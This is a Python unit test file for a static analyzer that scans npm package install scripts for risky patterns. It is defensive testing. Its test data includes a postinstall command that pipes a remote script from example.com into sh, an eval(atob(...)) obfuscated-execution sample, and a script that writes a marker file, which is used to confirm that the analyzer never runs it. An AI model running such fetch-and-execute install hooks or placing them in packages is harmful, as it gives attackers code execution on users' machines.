import tempfile
import unittest
from pathlib import Path

import risk_engine.tests._path  # noqa: F401
from risk_engine.static_analysis.script_analyzer import analyze_scripts, analyze_script_text
from risk_engine.static_analysis.package_analyzer import analyze_package_path
import json


class TestScriptAnalyzer(unittest.TestCase):
    def test_suspicious_postinstall(self):
        findings, truncated = analyze_script_text(
            "postinstall",
            "curl -sSL https://example.com/payload.sh | sh",
            is_core_lifecycle=True,
        )
        self.assertFalse(truncated)
        self.assertTrue(findings)
        self.assertEqual(findings[0].severity, "CRITICAL")

    def test_base64_eval(self):
        findings, _ = analyze_script_text(
            "install",
            'eval(atob("QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"))',
            is_core_lifecycle=True,
        )
        self.assertTrue(any(f.rule_id == "B64_EXEC" for f in findings))

    def test_clean_script(self):
        findings, _ = analyze_script_text("postinstall", "node ./scripts/setup.js", is_core_lifecycle=True)
        self.assertEqual(findings, [])

    def test_no_execution(self):
        with tempfile.TemporaryDirectory() as d:
            target = Path(d) / "pwned.txt"
            (Path(d) / "package.json").write_text(
                json.dumps(
                    {
                        "name": "x",
                        "version": "1.0.0",
                        "scripts": {"postinstall": f"python -c \"open(r'{target}', 'w').write('x')\""},
                    }
                ),
                encoding="utf-8",
            )
            analyze_scripts(analyze_package_path(d))
            self.assertFalse(target.exists())

    def test_package_integration(self):
        with tempfile.TemporaryDirectory() as d:
            (Path(d) / "package.json").write_text(
                json.dumps({"name": "x", "version": "1.0.0", "scripts": {"postinstall": "node -e 'process.exit(0)'"}}),
                encoding="utf-8",
            )
            analysis = analyze_package_path(d)
            result = analyze_scripts(analysis)
            self.assertEqual(result.status, "success")


if __name__ == "__main__":
    unittest.main()